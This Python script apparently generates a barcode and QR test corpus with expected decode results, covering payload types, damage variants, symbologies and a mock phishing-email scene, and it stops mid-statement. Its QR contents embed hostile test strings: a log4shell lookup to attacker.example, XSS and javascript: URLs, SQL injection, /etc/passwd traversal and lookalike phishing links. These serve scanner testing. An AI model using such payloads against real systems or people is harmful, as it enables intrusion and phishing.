#!/usr/bin/env -S uv run --script
# /// script
# requires-python = ">=3.12"
# dependencies = ["segno", "zint-bindings", "zxing-cpp", "pillow", "numpy", "cryptography"]
# ///
import base64
import io
import json
import re
import urllib.parse
import zlib
from pathlib import Path

import numpy as np
import segno
import zint
import zxingcpp
from PIL import Image, ImageDraw, ImageFilter, ImageFont

import auth_pairing
import passkey

barcode = Path(__file__).resolve().parent.parent
repo = barcode.parent.parent
expected = {}


def target(path):
    path = barcode / path
    path.parent.mkdir(parents=True, exist_ok=True)
    return path


def record(path, content, kind='QR Code'):
    expected[str(path.relative_to(barcode))] = {'format': kind, 'content': content}


def save(image, path, content, kind='QR Code', **options):
    path = target(path)
    image.save(path, **options)
    record(path, content, kind)


# QR rendering from a segno module matrix, so it can be damaged before rasterizing


def matrix(qr):
    return np.array([list(row) for row in qr.matrix], dtype=bool)


def render(modules, scale=8, border=4, fg=(0, 0, 0), bg=(255, 255, 255)):
    padded = np.pad(modules, border)
    pixels = np.kron(padded, np.ones((scale, scale), dtype=bool))
    rgb = np.where(pixels[..., None], np.array(fg, np.uint8), np.array(bg, np.uint8))
    return Image.fromarray(rgb.astype(np.uint8))


def qr(content, **options):
    return segno.make_qr(content, **options)


def save_qr(path, content, scale=8, **options):
    save(render(matrix(qr(content, **options)), scale), path, content)


# Content: what the QR code carries

text_utf8 = 'Blåbærsyltetøy, Ελληνικά, 日本語, 🦀'
content = {
    'text_ascii': 'Hello, test_files!',
    'numeric': '0123456789' * 4,
    'alphanumeric': 'HTTPS://EXAMPLE.COM/TEST-FILES',
    'url': 'https://example.com/test_files',
    'url_lookalike_phishing': 'https://login.example.com.account-verify.example/session?next=%2Fpay',
    'url_javascript': 'javascript:alert(document.domain)',
    'url_data_html': 'data:text/html,<script>alert(1)</script>',
    'xss': '<img src=x onerror=alert(1)>',
    'sql_injection': "' OR '1'='1' --",
    'path_traversal': '../../../../etc/passwd',
    'log4shell': '${jndi:ldap://attacker.example/a}',
    'format_string': '%s%s%s%n',
    'ansi_escape': '\x1b[2J\x1b[31mterminal was cleared\x1b[0m',
    'null_byte': 'before\x00after',
    'wifi': 'WIFI:T:WPA;S:test_files;P:p4ssw0rd;H:false;;',
    'wifi_escaped_hidden': r'WIFI:T:WPA;S:semi\;colon\,comma\:colon\\backslash;P:"p4ss;w0rd";H:true;;',
    'vcard': 'BEGIN:VCARD\nVERSION:4.0\nFN:Jane Doe\nN:Doe;Jane;;;\nEMAIL:jane.doe@example.com\nTEL:+47-555-00000\nEND:VCARD',
    'mecard': 'MECARD:N:Doe,Jane;TEL:+4755500000;EMAIL:jane.doe@example.com;;',
    'vevent': 'BEGIN:VEVENT\nSUMMARY:test_files release\nDTSTART:20261217T120000Z\nDTEND:20261217T130000Z\nEND:VEVENT',
    'geo': 'geo:59.9139,10.7522?q=Oslo',
    'tel': 'tel:+4755500000',
    'sms': 'SMSTO:+4755500000:hello from test_files',
    'mailto': 'mailto:jane.doe@example.com?subject=test_files&body=Hello%20there',
    'email_matmsg': 'MATMSG:TO:jane.doe@example.com;SUB:test_files;BODY:Hello there;;',
    'otpauth_totp': 'otpauth://totp/test_files:jane.doe@example.com?secret=JBSWY3DPEHPK3PXP&issuer=test_files&algorithm=SHA1&digits=6&period=30',
    'bitcoin_bip21': 'bitcoin:bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4?amount=0.001&label=test_files',
    'ethereum_eip681': 'ethereum:0x0000000000000000000000000000000000000000@1?value=1e15',
    'magnet': 'magnet:?xt=urn:btih:0000000000000000000000000000000000000000&dn=test_files',
    'epc_sepa_girocode': 'BCD\n002\n1\nSCT\n\nTest Files\nDE89370400440532013000\nEUR1.00\n\n\nFake payment',
    'gs1_digital_link': 'https://id.gs1.org/01/09506000134352/10/ABC123',
}


def crc16_ccitt(data):
    crc = 0xFFFF
    for byte in data.encode():
        crc ^= byte << 8
        for _ in range(8):
            crc = ((crc << 1) ^ 0x1021 if crc & 0x8000 else crc << 1) & 0xFFFF
    return crc


def tlv(tag, value):
    return f'{tag}{len(value):02d}{value}'


# EMVCo merchant-presented QR (PIX, Brazil), fake key
pix = (
    tlv('00', '01') + tlv('26', tlv('00', 'br.gov.bcb.pix') + tlv('01', 'jane.doe@example.com'))
    + tlv('52', '0000') + tlv('53', '986') + tlv('54', '1.00') + tlv('58', 'BR')
    + tlv('59', 'TEST FILES') + tlv('60', 'SAO PAULO') + tlv('62', tlv('05', '***')) + '6304'
)
content['emvco_pix'] = pix + f'{crc16_ccitt(pix):04X}'


def varint(value):
    out = bytearray()
    while value > 0x7F:
        out.append(value & 0x7F | 0x80)
        value >>= 7
    out.append(value)
    return bytes(out)


def proto_bytes(number, value):
    return varint(number << 3 | 2) + varint(len(value)) + value


def proto_int(number, value):
    return varint(number << 3) + varint(value)


# Google Authenticator export (protobuf MigrationPayload), fake secret
otp = (
    proto_bytes(1, b'Hello!\xde\xad\xbe\xef') + proto_bytes(2, b'jane.doe@example.com') + proto_bytes(3, b'test_files')
    + proto_int(4, 1) + proto_int(5, 1) + proto_int(6, 2)
)
migration = proto_bytes(1, otp) + proto_int(2, 1) + proto_int(3, 1) + proto_int(4, 0) + proto_int(5, 17)
content['otpauth_migration'] = 'otpauth-migration://offline?data=' + urllib.parse.quote(base64.b64encode(migration).decode(), safe='')


def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()


# SMART Health Card: numeric-encoded JWS, fake and unsigned
jws = '.'.join((
    b64url(b'{"zip":"DEF","alg":"ES256","kid":"fake"}'),
    b64url(zlib.compress(b'{"iss":"https://example.com","vc":{"type":["https://smarthealth.cards#health-card"]}}', wbits=-15)),
    b64url(bytes(64)),
))
content['smart_health_card'] = 'shc:/' + ''.join(f'{ord(c) - 45:02d}' for c in jws)

BASE45 = '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ $%*+-./:'


def base45(data):
    out = []
    for i in range(0, len(data) - 1, 2):
        n = data[i] * 256 + data[i + 1]
        out += [BASE45[n % 45], BASE45[n // 45 % 45], BASE45[n // 2025]]
    if len(data) % 2:
        out += [BASE45[data[-1] % 45], BASE45[data[-1] // 45]]
    return ''.join(out)


# EU Digital COVID Certificate: HC1 + base45(zlib(COSE)), fake COSE
content['eu_dcc_hc1'] = 'HC1:' + base45(zlib.compress(b'\xd2\x84\x43\xa1\x01\x26\xa0\x4afake cbor\x40'))

for name, value in content.items():
    save_qr(f'qr/content/{name}.png', value, error='m')

save_qr('qr/content/text_utf8_eci.png', text_utf8, encoding='utf-8', eci=True)

# Passkeys: FIDO hybrid transport codes as a desktop shows them, valid, broken and hostile (see passkey.py)
for name, (text, expect, note) in passkey.PAYLOADS.items():
    save_qr(f'qr/passkey/{name}.png', text, error='m')
    expected[f'qr/passkey/{name}.png'].update({'expect': expect, 'note': note, **passkey.decoded(text)})
text, expect, note = passkey.PAYLOADS['fido_hybrid_get_assertion']
save_qr('qr/passkey/fido_hybrid_byte_mode.png', text, error='m', mode='byte')
expected['qr/passkey/fido_hybrid_byte_mode.png'].update({'expect': expect, 'note': 'same as get_assertion, QR byte mode instead of alphanumeric',
                                                          **passkey.decoded(text)})
save_qr('qr/content/text_utf8_no_eci.png', text_utf8, encoding='utf-8')
save_qr('qr/content/text_latin1.png', 'Blåbærsyltetøy', encoding='iso-8859-1')
save_qr('qr/content/kanji_mode.png', '点茗漢字', mode='kanji')
binary = bytes(range(256))
image = render(matrix(qr(binary, mode='byte')))
save(image, 'qr/content/binary_all_bytes.png', 'hex:' + binary.hex())

# Authenticator enrollment and sign-in, wallets, device pairing (see auth_pairing.py); BankID frames also as an animated GIF
for folder, payloads in (('auth', auth_pairing.AUTH), ('pairing', auth_pairing.PAIRING)):
    for name, (text, expect, note) in payloads.items():
        save_qr(f'qr/{folder}/{name}.png', text, error='m')
        expected[f'qr/{folder}/{name}.png'].update({'expect': expect, 'note': note})
frames = [Image.open(barcode / f'qr/auth/bankid_animated_t{t}.png').convert('L') for t in range(3)]
gif = target('qr/auth/bankid_animated.gif')
frames[0].save(gif, save_all=True, append_images=frames[1:], duration=1000, loop=0)
record(gif, auth_pairing.AUTH['bankid_animated_t0'][0])
expected['qr/auth/bankid_animated.gif'].update({'expect': 'valid', 'note': 'frames t0, t1, t2, 1 s each; content is frame 0',
                                               'frames': [auth_pairing.bankid(t) for t in range(3)]})

# Swiss QR-bill: QR-IBAN example from SIX, Swiss cross overlay (46 mm symbol, 7 mm cross)
swiss = '\n'.join([
    'SPC', '0200', '1', 'CH4431999123000889012', 'S', 'Test Files', 'Teststrasse', '1', '8000', 'Zurich', 'CH',
    '', '', '', '', '', '', '', '1.00', 'CHF', 'S', 'Jane Doe', 'Testweg', '2', '3000', 'Bern', 'CH',
    'QRR', '210000000003139471430009017', 'Fake bill', 'EPD',
])
modules = matrix(qr(swiss, error='m', boost_error=False))
image = render(modules, border=4)
draw = ImageDraw.Draw(image)
side, centre = modules.shape[0] * 8, image.width // 2
half = round(side * 7 / 46 / 2)
draw.rectangle((centre - half, centre - half, centre + half, centre + half), fill='white')
draw.rectangle((centre - half + 3, centre - half + 3, centre + half - 3, centre + half - 3), fill='black')
arm, width = round(half * 0.6), round(half * 0.2)
draw.rectangle((centre - width, centre - arm, centre + width, centre + arm), fill='white')
draw.rectangle((centre - arm, centre - width, centre + arm, centre + width), fill='white')
save(image, 'qr/content/swiss_qr_bill.png', swiss)


def zint_symbol(symbology, data, scale=4, **attributes):
    symbol = zint.Symbol()
    symbol.symbology = getattr(zint.Symbology, symbology)
    symbol.scale = scale
    for name, value in attributes.items():
        setattr(symbol, name, value)
    return symbol, data


def save_zint(path, symbology, data, kind, scale=4, **attributes):
    path = target(path)
    symbol, data = zint_symbol(symbology, data, scale, **attributes)
    symbol.outfile = str(path)
    symbol.encode(data)
    symbol.print()
    record(path, data, kind)


save_zint('qr/content/gs1_fnc1.png', 'QRCODE', '[01]09506000134352[17]271231[10]ABC123', 'QR Code', input_mode=zint.InputMode.GS1)
save_zint('qr/content/hibc_health_industry.png', 'HIBC_QR', 'A123BJC5D6E71', 'QR Code')
save_zint('qr/content/upnqr_slovenia.png', 'UPNQR', 'UPNQR\n\n\n\n\nJane Doe\nTestna 1\n1000 Ljubljana\n00000000100\n\n\nOTHR\nFake payment\n\nSI56020170014356205\nSI00\nTest Files\nTestna 2\n1000 Ljubljana\n', 'QR Code')

# Variants: versions, error correction, masks, sizes, colours, styles, structured append

lorem = (repo / 'archive_compressed' / '_sourcefiles' / 'lorem1.txt').read_text()
base = 'https://example.com/test_files/image/barcode/qr'
save_qr('qr/variant/version_1_smallest.png', 'HELLO', version=1, error='l')
save_qr('qr/variant/version_40_ec_l_2953_bytes.png', (lorem * 10).encode()[:2953], version=40, error='l', mode='byte', scale=4)
expected['qr/variant/version_40_ec_l_2953_bytes.png']['content'] = (lorem * 10)[:2953]
save_qr('qr/variant/version_40_ec_h_1273_bytes.png', (lorem * 10).encode()[:1273], version=40, error='h', mode='byte', scale=4)
expected['qr/variant/version_40_ec_h_1273_bytes.png']['content'] = (lorem * 10)[:1273]
for level in 'lmqh':
    save_qr(f'qr/variant/error_correction_{level}.png', base, error=level, boost_error=False)
for mask in range(8):
    save_qr(f'qr/variant/mask_{mask}.png', base, mask=mask, error='m', boost_error=False)

for version, value in (('M1', '12345'), ('M2', 'HELLO'), ('M3', 'hello mqr'), ('M4', 'HTTPS://EX.CO/MICRO')):
    symbol = segno.make_micro(value, version=version)
    save(render(matrix(symbol), border=2), f'qr/variant/micro_qr_{version.lower()}.png', value, 'Micro QR Code')
save_zint('qr/variant/rmqr_default.png', 'RMQR', 'rectangular micro QR', 'rMQR Code')
save_zint('qr/variant/rmqr_r7x139.png', 'RMQR', 'rMQR R7x139', 'rMQR Code', option_2=5)

sequence = segno.make_sequence(lorem[:400], symbol_count=3, error='m')
parts = []
for index, symbol in enumerate(sequence, 1):
    parts.append(render(matrix(symbol)))
    save(parts[-1], f'qr/variant/structured_append_{index}_of_3.png', f'part {index} of 3: {lorem[:400]!r}')
combined = Image.new('RGB', (sum(part.width for part in parts), parts[0].height), 'white')
for index, part in enumerate(parts):
    combined.paste(part, (index * part.width, 0))
save(combined, 'qr/variant/structured_append_all_in_one.png', lorem[:400])

modules = matrix(qr(base, error='h'))
save(render(modules, fg=(255, 255, 255), bg=(0, 0, 0)), 'qr/variant/inverted.png', base)
save(render(modules, fg=(20, 40, 120), bg=(250, 230, 120)), 'qr/variant/colour_blue_on_yellow.png', base)
save(render(modules, fg=(220, 0, 0), bg=(255, 255, 255)), 'qr/variant/colour_red_on_white.png', base)
save(render(modules, fg=(255, 255, 0), bg=(255, 255, 255)), 'qr/variant/colour_yellow_on_white_no_contrast.png', base)
transparent = render(modules).convert('RGBA')
transparent.putalpha(render(modules).convert('L').point(lambda value: 255 - value))
save(transparent, 'qr/variant/transparent_background.png', base)
save(render(modules, border=0), 'qr/variant/no_quiet_zone.png', base)
save(render(modules, border=1), 'qr/variant/quiet_zone_1_module.png', base)
save(render(modules, scale=1), 'qr/variant/module_1px.png', base)
save(render(modules, scale=2), 'qr/variant/module_2px.png', base)
save(render(modules, scale=40), 'qr/variant/module_40px.png', base)
save(render(modules).transpose(Image.Transpose.FLIP_LEFT_RIGHT), 'qr/variant/mirrored.png', base)
save(render(modules).rotate(90, expand=True), 'qr/variant/rotated_90.png', base)
save(render(modules).rotate(45, expand=True, fillcolor='white'), 'qr/variant/rotated_45.png', base)
save(render(modules).rotate(180), 'qr/variant/upside_down.png', base)


def styled(modules, shape, scale=12, border=4):
    size = (modules.shape[0] + 2 * border) * scale
    image = Image.new('RGB', (size, size), 'white')
    draw = ImageDraw.Draw(image)
    for y, x in zip(*np.nonzero(modules)):
        box = ((x + border) * scale + 1, (y + border) * scale + 1, (x + border + 1) * scale - 1, (y + border + 1) * scale - 1)
        if shape == 'dots':
            draw.ellipse(box, fill='black')
        else:
            draw.rounded_rectangle(box, radius=scale // 3, fill='black')
    return image


save(styled(modules, 'dots'), 'qr/variant/style_dots.png', base)
save(styled(modules, 'rounded'), 'qr/variant/style_rounded.png', base)

image = render(modules, scale=10)
draw = ImageDraw.Draw(image)
logo = image.width // 4
box = ((image.width - logo) // 2, (image.height - logo) // 2, (image.width + logo) // 2, (image.height + logo) // 2)
draw.rounded_rectangle(box, radius=logo // 6, fill=(200, 30, 60), outline='white', width=6)
draw.text((image.width // 2, image.height // 2), 'TF', fill='white', anchor='mm', font=ImageFont.load_default(logo // 2))
save(image, 'qr/variant/logo_in_centre_ec_h.png', base)


def zint_image(symbology, data, scale=4, **attributes):
    symbol, data = zint_symbol(symbology, data, scale, **attributes)
    symbol.output_options = zint.OutputOptions.BARCODE_MEMORY_FILE
    symbol.outfile = 'out.png'
    symbol.encode(data)
    symbol.print()
    return Image.open(io.BytesIO(bytes(symbol.memfile))).convert('RGB')


codes = [
    render(matrix(qr(f'{base}/{index}', error='m')), scale=6) for index in range(4)
]
canvas = Image.new('RGB', (codes[0].width * 2 + 60, codes[0].height * 2 + 60), 'white')
for index, code in enumerate(codes):
    canvas.paste(code, (index % 2 * (code.width + 60), index // 2 * (code.height + 60)))
save(canvas, 'qr/variant/four_codes_in_one_image.png', [f'{base}/{index}' for index in range(4)])

mixed = [
    render(matrix(qr(base, error='m')), scale=6),
    zint_image('DATAMATRIX', 'data matrix next to a QR code', scale=6),
    zint_image('EANX', '590123412345', scale=3),
    zint_image('AZTEC', 'aztec next to a QR code', scale=6),
]
canvas = Image.new('RGB', (sum(image.width for image in mixed) + 40 * len(mixed), max(image.height for image in mixed) + 40), 'white')
x = 20
for image in mixed:
    canvas.paste(image, (x, 20))
    x += image.width + 40
save(canvas, 'qr/variant/mixed_symbologies.png', [base, 'data matrix next to a QR code', '5901234123457', 'aztec next to a QR code'], 'mixed')


def perspective_coefficients(source, destination):
    rows = []
    for (x, y), (u, v) in zip(destination, source):
        rows.append([x, y, 1, 0, 0, 0, -u * x, -u * y])
        rows.append([0, 0, 0, x, y, 1, -v * x, -v * y])
    return np.linalg.solve(np.array(rows, float), np.array(source, float).reshape(8))


def perspective(image, corners, size=None, fill='white'):
    size = size or image.size
    w, h = image.size
    coefficients = perspective_coefficients([(0, 0), (w, 0), (w, h), (0, h)], corners)
    return image.transform(size, Image.Transform.PERSPECTIVE, coefficients, Image.Resampling.BICUBIC, fillcolor=fill)


clean = render(modules)
w, h = clean.size
save(perspective(clean, [(60, 20), (w - 10, 70), (w - 40, h - 30), (20, h - 5)]), 'qr/variant/perspective.png', base)
save(perspective(clean, [(w * 0.3, 10), (w * 0.7, 10), (w - 5, h - 5), (5, h - 5)]), 'qr/variant/perspective_steep.png', base)

photo = Image.open(repo / 'image' / 'object' / 'bunch_of_purple_grapes_on_white_bkgnd_2400x1600.jpg').convert('RGB')
photo = photo.resize((1200, 800), Image.Resampling.LANCZOS)
mask = perspective(Image.new('L', clean.size, 255), [(700, 300), (1000, 340), (980, 640), (690, 600)], photo.size, fill=0)
warped = perspective(clean, [(700, 300), (1000, 340), (980, 640), (690, 600)], photo.size)
on_photo = Image.composite(warped, photo, mask)
save(on_photo, 'qr/variant/on_photo_perspective.jpg', base, quality=85)
art = render(modules, scale=24).resize((800, 800), Image.Resampling.NEAREST)
background = photo.crop((200, 0, 1000, 800))
save(Image.blend(background, art, 0.35), 'qr/variant/blended_into_photo.jpg', base, quality=90)

# Formats segno writes natively

symbol = qr(base, error='m')
for kind in ('svg', 'eps', 'pdf', 'txt', 'ans', 'pbm', 'pam', 'ppm', 'xbm', 'xpm', 'tex'):
    path = target(f'qr/format/qr.{kind}')
    symbol.save(path, kind=kind, **({} if kind in ('txt', 'ans') else {'scale': 4}))
    record(path, base)
# Fixed timestamps (same length, so PDF xref offsets stay valid)
for name, pattern, fixed in (
    ('qr.pdf', rb'D:\d{14}[^)]*', b"D:20130624000000+00'00'"),
    ('qr.eps', rb'%%CreationDate: [^\n]*', b'%%CreationDate: 2013-06-24 00:00:00'),
    ('qr.tex', rb'% Date: +[^\n]*', b'% Date:     2013-06-24T00:00:00'),
):
    path = barcode / 'qr' / 'format' / name
    data, count = re.subn(pattern, fixed, path.read_bytes())
    assert count == 1, name
    path.write_bytes(data)
with target('qr/format/qr_unicode_half_blocks.txt').open('w') as file:
    symbol.terminal(out=file, compact=True)
record(barcode / 'qr/format/qr_unicode_half_blocks.txt', base)
with target('qr/format/qr_ascii_hash.txt').open('w') as file:
    for row in np.pad(matrix(symbol), 4):
        file.write(''.join('##' if module else '  ' for module in row).rstrip() + '\n')
record(barcode / 'qr/format/qr_ascii_hash.txt', base)
save_zint('qr/format/qr_zint.svg', 'QRCODE', base, 'QR Code')
save_zint('qr/format/qr_zint.emf', 'QRCODE', base, 'QR Code')

# Damaged: noise, blur, occlusion, missing patterns, flipped modules, distortion

rng = np.random.default_rng(17)
levels = {'l': matrix(qr(base, error='l', boost_error=False)), 'h': matrix(qr(base, error='h', boost_error=False))}


def gray(image):
    return np.asarray(image.convert('L'), dtype=float)


def from_gray(pixels):
    return Image.fromarray(np.clip(pixels, 0, 255).astype(np.uint8))


def function_pattern(size):
    reserved = np.zeros((size, size), dtype=bool)
    reserved[:9, :9] = reserved[:9, -8:] = reserved[-8:, :9] = True
    reserved[6, :] = reserved[:, 6] = True
    return reserved


for level, modules in levels.items():
    clean = render(modules)
    pixels = gray(clean)
    for percent in (1, 3, 10):
        noisy = pixels.copy()
        hit = rng.random(noisy.shape) < percent / 100
        noisy[hit] = rng.choice([0, 255], hit.sum())
        save(from_gray(noisy), f'qr/damaged/noise_salt_pepper_{percent}pct_ec_{level}.png', base)
    for sigma in (20, 60, 90):
        save(from_gray(pixels + rng.normal(0, sigma, pixels.shape)), f'qr/damaged/noise_gaussian_sigma{sigma}_ec_{level}.png', base)
    for percent in (1, 3, 8):
        flipped = modules.copy()
        data = ~function_pattern(modules.shape[0])
        hit = (rng.random(modules.shape) < percent / 100) & data
        flipped[hit] = ~flipped[hit]
        save(render(flipped), f'qr/damaged/flipped_modules_{percent}pct_ec_{level}.png', base)
    for percent in (3, 15, 25):
        occluded = clean.copy()
        side = int(modules.shape[0] * 8 * (percent / 100) ** 0.5)
        x = y = (occluded.width - side) // 2
        ImageDraw.Draw(occluded).rectangle((x, y + side // 3, x + side, y + side + side // 3), fill=(90, 60, 40))
        save(occluded, f'qr/damaged/occluded_{percent}pct_ec_{level}.png', base)

modules = levels['h']
clean = render(modules)
pixels = gray(clean)
size = modules.shape[0]
for radius in (2, 4, 8):
    save(clean.filter(ImageFilter.GaussianBlur(radius)), f'qr/damaged/blur_gaussian_r{radius}.png', base)
motion = sum(np.roll(pixels, shift, axis=1) for shift in range(-6, 7)) / 13
save(from_gray(motion), 'qr/damaged/blur_motion.png', base)
save(clean, 'qr/damaged/jpeg_quality_5.jpg', base, quality=5)
save(from_gray(120 + pixels / 255 * 30), 'qr/damaged/low_contrast.png', base)
x = np.linspace(1.0, 0.15, pixels.shape[1])
y = np.linspace(-1, 1, pixels.shape[0])[:, None]
shadow = np.clip(1 - 0.6 * np.exp(-((np.linspace(-1, 1, pixels.shape[1]) - 0.3) ** 2 + y ** 2) / 0.1), 0, 1)
save(from_gray(pixels * x * shadow + 15), 'qr/damaged/uneven_lighting.png', base)
save(clean.convert('L').filter(ImageFilter.GaussianBlur(3)).convert('1').convert('L'), 'qr/damaged/halftone_dithered.png', base)
small = clean.resize((round(clean.width / 9), round(clean.height / 9)), Image.Resampling.BILINEAR)
save(small.resize(clean.size, Image.Resampling.NEAREST), 'qr/damaged/pixelated_below_1px_per_module.png', base)
rows, cols = np.indices(pixels.shape)
wave = pixels[np.clip(rows + (12 * np.sin(cols / 25)).astype(int), 0, pixels.shape[0] - 1), cols]
save(from_gray(wave), 'qr/damaged/wave_distortion.png', base)
radius = np.hypot(rows - pixels.shape[0] / 2, cols - pixels.shape[1] / 2) / (pixels.shape[0] / 2)
factor = 1 + 0.25 * radius ** 2
barrel = pixels[
    np.clip((pixels.shape[0] / 2 + (rows - pixels.shape[0] / 2) / factor).astype(int), 0, pixels.shape[0] - 1),
    np.clip((pixels.shape[1] / 2 + (cols - pixels.shape[1] / 2) / factor).astype(int), 0, pixels.shape[1] - 1),
]
save(from_gray(barrel), 'qr/damaged/barrel_distortion.png', base)
scratched = clean.copy()
draw = ImageDraw.Draw(scratched)
for _ in range(12):
    points = rng.integers(0, scratched.width, 4).tolist()
    draw.line(points, fill=tuple(int(c) for c in rng.choice([0, 255], 3)), width=int(rng.integers(2, 6)))
save(scratched, 'qr/damaged/scratched.png', base)
save(clean.crop((0, 0, clean.width, int(clean.height * 0.82))), 'qr/damaged/cropped_bottom.png', base)
save(clean.crop((int(clean.width * 0.2), int(clean.height * 0.2), clean.width, clean.height)), 'qr/damaged/cropped_corner_finder_missing.png', base)

for name, region in (
    ('finder_pattern_top_left_erased', (slice(0, 7), slice(0, 7))),
    ('timing_pattern_erased', (slice(6, 7), slice(8, size - 8))),
):
    damaged = modules.copy()
    damaged[region] = False
    save(render(damaged), f'qr/damaged/{name}.png', base)
damaged = modules.copy()
for row, col in [(8, c) for c in range(9) if c != 6] + [(r, 8) for r in range(9) if r != 6] + [(8, size - 1 - c) for c in range(8)] + [(size - 1 - r, 8) for r in range(7)]:
    damaged[row, col] = ~damaged[row, col]
save(render(damaged), 'qr/damaged/format_information_inverted.png', base)
damaged = modules.copy()
for row, col in ((0, 0), (0, size - 7), (size - 7, 0)):
    damaged[row:row + 7, col:col + 7] = False
save(render(damaged), 'qr/damaged/all_finder_patterns_erased.png', base)

realistic = perspective(clean, [(40, 30), (clean.width - 20, 60), (clean.width - 50, clean.height - 25), (15, clean.height - 10)])
realistic = gray(realistic.filter(ImageFilter.GaussianBlur(1.5)))
realistic = from_gray(realistic * np.linspace(1.0, 0.45, realistic.shape[1]) + rng.normal(0, 18, realistic.shape) + 10)
save(realistic, 'qr/damaged/photographed_perspective_blur_noise_shadow.jpg', base, quality=60)

buffer = io.BytesIO()
clean.save(buffer, format='PNG')
path = target('qr/damaged/truncated.png')
path.write_bytes(buffer.getvalue()[: len(buffer.getvalue()) * 6 // 10])
record(path, base)

# Other 2D symbologies

boarding_pass = 'M1DOE/JANE            EABC123 OSLBGOSK 0123 351Y012A0001 100'
aamva = '@\n\x1e\rANSI 636000100002DL00410000ZV00000000DLDAQT64235789\nDCSDOE\nDACJANE\nDBB01011990\nDBA01012030\nDAJOS\r'
for name, symbology, data, kind, attributes in (
    ('data_matrix', 'DATAMATRIX', 'data matrix test_files', 'DataMatrix', {}),
    ('data_matrix_rectangular', 'DATAMATRIX', 'rectangular data matrix', 'DataMatrix', {'option_3': zint.DataMatrixOptions.DMRE, 'option_2': 30}),
    ('data_matrix_gs1', 'DATAMATRIX', '[01]09506000134352[17]271231[10]ABC123', 'DataMatrix', {'input_mode': zint.InputMode.GS1}),
    ('aztec', 'AZTEC', 'aztec test_files', 'Aztec', {}),
    ('aztec_rune', 'AZRUNE', '123', 'Aztec Rune', {}),
    ('aztec_boarding_pass_bcbp', 'AZTEC', boarding_pass, 'Aztec', {}),
    ('pdf417', 'PDF417', 'pdf417 test_files', 'PDF417', {}),
    ('pdf417_compact', 'PDF417COMP', 'compact pdf417', 'PDF417', {}),
    ('pdf417_boarding_pass_bcbp', 'PDF417', boarding_pass, 'PDF417', {}),
    ('pdf417_driver_license_aamva', 'PDF417', aamva, 'PDF417', {}),
    ('micro_pdf417', 'MICROPDF417', 'micro pdf417', 'MicroPDF417', {}),
    ('maxicode', 'MAXICODE', 'maxicode test_files', 'MaxiCode', {}),
    ('dotcode', 'DOTCODE', 'dotcode test_files', 'DotCode', {}),
    ('han_xin', 'HANXIN', 'han xin 汉信码', 'Han Xin', {}),
    ('grid_matrix', 'GRIDMATRIX', 'grid matrix', 'Grid Matrix', {}),
    ('code_one', 'CODEONE', 'code one', 'Code One', {}),
    ('ultracode_colour', 'ULTRA', 'ultracode test_files', 'Ultracode', {}),
    ('codablock_f', 'CODABLOCKF', 'codablock-f test_files', 'Codablock-F', {}),
    ('code_16k', 'CODE16K', 'code 16k test', 'Code 16K', {}),
    ('code_49', 'CODE49', 'CODE 49 TEST', 'Code 49', {}),
):
    save_zint(f'matrix_2d/{name}.png', symbology, data, kind, **attributes)

# Linear (1D), retail, logistics and postal

for name, symbology, data, kind, attributes in (
    ('ean_13', 'EANX', '590123412345', 'EAN-13', {}),
    ('ean_13_addon_5', 'EANX', '590123412345+12345', 'EAN-13', {}),
    ('ean_8', 'EANX', '9638507', 'EAN-8', {}),
    ('upc_a', 'UPCA', '03600029145', 'UPC-A', {}),
    ('upc_e', 'UPCE', '0123456', 'UPC-E', {}),
    ('isbn', 'ISBNX', '9780306406157', 'ISBN', {}),
    ('ean_13_composite_cc_a', 'EANX_CC', '[99]1234-abcd', 'EAN-13 + CC', {'primary': '331234567890', 'input_mode': zint.InputMode.GS1, 'option_1': 1}),
    ('code_128', 'CODE128', 'test_files 123', 'Code128', {}),
    ('gs1_128', 'GS1_128', '[01]09506000134352[10]ABC123', 'GS1-128', {}),
    ('code_39', 'CODE39', 'TEST-FILES 123', 'Code39', {}),
    ('code_39_extended', 'EXCODE39', 'test_files', 'Code39', {}),
    ('code_93', 'CODE93', 'TEST93', 'Code93', {}),
    ('code_11', 'CODE11', '123-45', 'Code 11', {}),
    ('itf_14', 'ITF14', '1540014128876', 'ITF', {}),
    ('interleaved_2_of_5', 'C25INTER', '12345678', 'ITF', {}),
    ('codabar', 'CODABAR', 'A40156B', 'Codabar', {}),
    ('msi_plessey', 'MSI_PLESSEY', '1234567', 'MSI Plessey', {}),
    ('telepen', 'TELEPEN', 'Test', 'Telepen', {}),
    ('pharmacode', 'PHARMA', '1234', 'Pharmacode', {}),
    ('pzn', 'PZN', '123456', 'PZN', {}),
    ('logmars', 'LOGMARS', 'TESTFILES', 'LOGMARS', {}),
    ('vin', 'VIN', '1M8GDM9AXKP042788', 'VIN', {}),
    ('upu_s10', 'UPU_S10', 'EE876543216CA', 'UPU S10', {}),
    ('channel_code', 'CHANNEL', '1234', 'Channel Code', {}),
    ('gs1_databar_omni', 'DBAR_OMN', '0950600013435', 'DataBar', {}),
    ('gs1_databar_limited', 'DBAR_LTD', '0950600013435', 'DataBarLimited', {}),
    ('gs1_databar_expanded', 'DBAR_EXP', '[01]09506000134352[3103]000150', 'DataBarExpanded', {}),
    ('gs1_databar_stacked', 'DBAR_STK', '0950600013435', 'DataBar', {}),
    ('postnet', 'POSTNET', '12345', 'POSTNET', {}),
    ('planet', 'PLANET', '12345678901', 'PLANET', {}),
    ('usps_intelligent_mail', 'USPS_IMAIL', '00270123456200800001-12345', 'USPS Intelligent Mail', {}),
    ('royal_mail_rm4scc', 'RM4SCC', 'SN34RD1A', 'RM4SCC', {}),
    ('kix_netherlands', 'KIX', '2500GG30250', 'KIX', {}),
    ('japan_post', 'JAPANPOST', '15400233-16-4-205', 'Japan Post', {}),
    ('australia_post', 'AUSPOST', '96184209', 'Australia Post', {}),
    ('korea_post', 'KOREAPOST', '123456', 'Korea Post', {}),
):
    save_zint(f'linear_1d/{name}.png', symbology, data, kind, scale=2, **attributes)

# Scenes: QR phishing in an email screenshot, a QR nested in a QR, version 40 codes photographed off a screen

lookalike = 'https://test-fi1es.example/it/password-reset?u=jane.doe'  # digit 1 for l
email = Image.new('RGB', (900, 640), (255, 255, 255))
draw = ImageDraw.Draw(email)
draw.rectangle([0, 0, 900, 56], fill=(240, 242, 245))
draw.text((20, 14), 'Inbox', font=ImageFont.load_default(24), fill=(40, 40, 40))
for i, line in enumerate(('From: IT Service Desk <it-support@test-files.example>', 'To: jane.doe@test-files.example',
                          'Subject: Action required: your password expires today')):
